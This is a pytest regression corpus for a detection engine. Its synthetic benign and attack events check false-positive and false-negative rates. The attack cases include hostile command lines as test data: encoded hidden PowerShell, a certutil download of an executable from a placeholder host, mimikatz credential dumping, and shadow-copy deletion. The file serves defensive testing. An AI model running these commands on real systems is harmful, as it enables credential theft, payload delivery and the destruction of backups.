"""
Detection FP/FN regression corpus (26 scenarios). Each benign scenario must stay silent (or below its
severity ceiling); each attack scenario must fire. Replaces the previous 5+4 scenario spot check.
Gate: precision >= 0.95 and recall >= 0.95 over the whole corpus.
"""
import pytest
from backend.engine.detection_engine import DetectionEngine

RANK = {"info": 0, "low": 1, "medium": 2, "high": 3, "critical": 4}
CASES = []
def case(name, events, expect_fire, note="", setup=None):
    CASES.append((name, events, expect_fire, note, setup))

# ---------- BENIGN (must NOT fire) ----------
case("benign: PS Out-File -Encoding utf8", [{"id":"b1","source":"EDR","eventType":"Process Creation","process_name":"powershell.exe","commandLine":"powershell.exe Get-Content a.txt | Out-File b.txt -Encoding utf8","host":"WS1","user":"alice"}], False)
case("benign: firewall log with port 46250", [{"id":"b2","source":"Firewall","eventType":"Connection Allowed","rawLog":"ACCEPT src=10.0.0.5 dst=8.8.8.8 sport=46250 dport=53","host":"FW1","sourceIp":"10.0.0.5"}], False)
case("benign: firewall 4625 x5 -> 4624 success (numbers only)",
     [{"id":f"b3-{i}","source":"Firewall","eventType":"Connection Allowed","rawLog":f"ACCEPT sport=4625{i} dport=443","host":"FW1","user":"svc","sourceIp":"10.0.0.7"} for i in range(5)]
     + [{"id":"b3-s","source":"Firewall","eventType":"Connection Allowed","rawLog":"ACCEPT sport=46240 dport=443","host":"FW1","user":"svc","sourceIp":"10.0.0.7"}], False)
case("benign: 'Auth service health check failed' x5", [{"id":f"b4-{i}","source":"App","eventType":"Auth service health check failed","host":"APP1","user":"svc-app","sourceIp":"10.1.1.1"} for i in range(5)], False)
case("benign: user mistypes pw 3x then logs in", 
     [{"id":f"b5-{i}","eventId":4625,"source":"Windows","host":"WS2","user":"bob","sourceIp":"10.5.5.5"} for i in range(3)]
     + [{"id":"b5-s","eventId":4624,"source":"Windows","host":"WS2","user":"bob","sourceIp":"10.5.5.5"}], False)
case("benign: user locked out (5 typos, same internal IP) [<=medium]",
     [{"id":f"b6-{i}","eventId":4625,"source":"Windows","host":"WS3","user":"carol","sourceIp":"10.5.5.9"} for i in range(5)], ("max","medium"))
case("benign: IT admin creates user (4720) [<=medium]", [{"id":"b7","eventId":4720,"source":"Windows Security","host":"DC1","user":"itadmin"}], ("max","medium"))
case("benign: Windows creates scheduled task (4698) as SYSTEM", [{"id":"b8","eventId":4698,"source":"Windows Security","host":"WS4","user":"SYSTEM"}], False)
case("benign: AV scans lsass (Sysmon 10, MsMpEng)", [{"id":"b9","eventId":10,"source":"Sysmon","host":"WS5","user":"SYSTEM","targetImage":"C:\\Windows\\System32\\lsass.exe","sourceImage":"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe","grantedAccess":"0x1000"}], False)
case("benign: vuln scanner hits 20 ports (allowlisted scanner)", [{"id":f"b10-{i}","source":"Firewall","sourceIp":"10.9.9.9","dst_port":1000+i,"host":"FW1"} for i in range(20)], False, "", lambda e: e.add_suppression_filter("DET-NET-001","sourceIp","10.9.9.9"))
case("benign: sysmon Event 8 from debugger [<=medium]", [{"id":"b11","eventId":8,"source":"Sysmon","host":"DEV1","user":"dev","processName":"C:\\Program Files\\Microsoft VS Code\\Code.exe"}], ("max","medium"))

# ---------- MALICIOUS (MUST fire) ----------
case("attack: encoded powershell", [{"id":"a1","source":"EDR","eventType":"Process Creation","process_name":"powershell.exe","commandLine":"powershell.exe -NoP -W Hidden -enc SQBFAFgA","host":"WS6","user":"eve"}], True)
case("attack: Word spawns powershell (no encoding)", [{"id":"a2","source":"EDR","eventType":"Process Creation","process_name":"powershell.exe","parentProcess":"WINWORD.EXE","commandLine":"powershell.exe -c calc","host":"WS7","user":"eve"}], True)
case("attack: Word spawns cmd.exe /c certutil", [{"id":"a3","source":"EDR","eventType":"Process Creation","process_name":"cmd.exe","parentProcess":"EXCEL.EXE","commandLine":"cmd.exe /c certutil -urlcache -f http://x/y.exe y.exe","host":"WS8","user":"eve"}], True)
case("attack: mimikatz sekurlsa", [{"id":"a4","source":"EDR","eventType":"Process Creation","process_name":"m.exe","commandLine":"m.exe sekurlsa::logonpasswords","host":"WS9","user":"eve"}], True)
case("attack: renamed mimikatz via 'sekurlsa' only", [{"id":"a4b","source":"EDR","eventType":"Process Creation","process_name":"x.exe","commandLine":"x.exe privilege::debug sekurlsa::logonpasswords","host":"WS9","user":"eve"}], True)
case("attack: vssadmin delete shadows", [{"id":"a5","source":"EDR","eventType":"Process Creation","process_name":"vssadmin.exe","commandLine":"vssadmin delete shadows /all /quiet","host":"WS10","user":"eve"}], True)
case("attack: password spray (1 IP, 8 users, 1 try each)", [{"id":f"a6-{i}","eventId":4625,"source":"Windows","host":"DC2","user":f"user{i}","sourceIp":"203.0.113.9"} for i in range(8)], True)
case("attack: brute force 12 failures one IP/user", [{"id":f"a7-{i}","eventId":4625,"source":"Windows","host":"DC3","user":"admin","sourceIp":"203.0.113.50"} for i in range(12)], True)
case("attack: 12 failures then success same IP", [{"id":f"a8-{i}","eventId":4625,"source":"Windows","host":"DC4","user":"admin","sourceIp":"203.0.113.51"} for i in range(12)]+[{"id":"a8-s","eventId":4624,"source":"Windows","host":"DC4","user":"admin","sourceIp":"203.0.113.51"}], True)
case("attack: event log cleared 1102", [{"id":"a9","eventId":1102,"source":"Windows Security","host":"DC5","user":"eve"}], True)
case("attack: lsass access 0x1010 by unknown binary", [{"id":"a10","eventId":10,"source":"Sysmon","host":"WS11","user":"eve","targetImage":"C:\\Windows\\System32\\lsass.exe","sourceImage":"C:\\Users\\Public\\x.exe","grantedAccess":"0x1010"}], True)
case("attack: port scan 20 ports in 1s", [{"id":f"a11-{i}","source":"Firewall","sourceIp":"198.51.100.7","dst_port":2000+i,"host":"FW2"} for i in range(20)], True)
case("attack: FIM /etc/shadow modified", [{"id":"a12","source":"FIM","category":"file","action":"modified","file_path":"/etc/shadow","host":"LNX1","user":"root"}], True)
case("attack: new local admin via 4732", [{"id":"a13","eventId":4732,"source":"Windows Security","host":"DC6","user":"eve"}], True)
case("attack: ssh brute force linux (Failed password) x6", [{"id":f"a14-{i}","source":"Linux","rawLog":"sshd[1]: Failed password for root from 203.0.113.77 port 2222 ssh2","host":"LNX2","user":"root","sourceIp":"203.0.113.77"} for i in range(6)], True)



def _run(events, setup):
    eng = DetectionEngine()
    fired = []
    eng._trigger_alert = lambda **kw: fired.append((kw["rule_id"], kw["severity"], kw["technique_id"]))
    if setup:
        setup(eng)
    for e in events:
        eng.process_event(e)
    return fired


@pytest.mark.parametrize("name,events,expect,note,setup", CASES, ids=[c[0] for c in CASES])
def test_corpus_case(name, events, expect, note, setup):
    fired = _run(events, setup)
    if expect is True:
        assert fired, f"MISSED ATTACK: {name}"
    elif expect is False:
        assert not fired, f"FALSE POSITIVE: {name} -> {fired}"
    else:
        assert max((RANK[f[1]] for f in fired), default=-1) <= RANK[expect[1]], f"TOO SEVERE: {name} -> {fired}"


def test_corpus_precision_recall_gate():
    tp = fp = fn = 0
    for name, events, expect, note, setup in CASES:
        fired = _run(events, setup)
        if expect is True:
            tp += bool(fired); fn += (not fired)
        elif expect is False:
            fp += bool(fired)
        else:
            fp += max((RANK[f[1]] for f in fired), default=-1) > RANK[expect[1]]
    assert tp / max(tp + fp, 1) >= 0.95 and tp / max(tp + fn, 1) >= 0.95
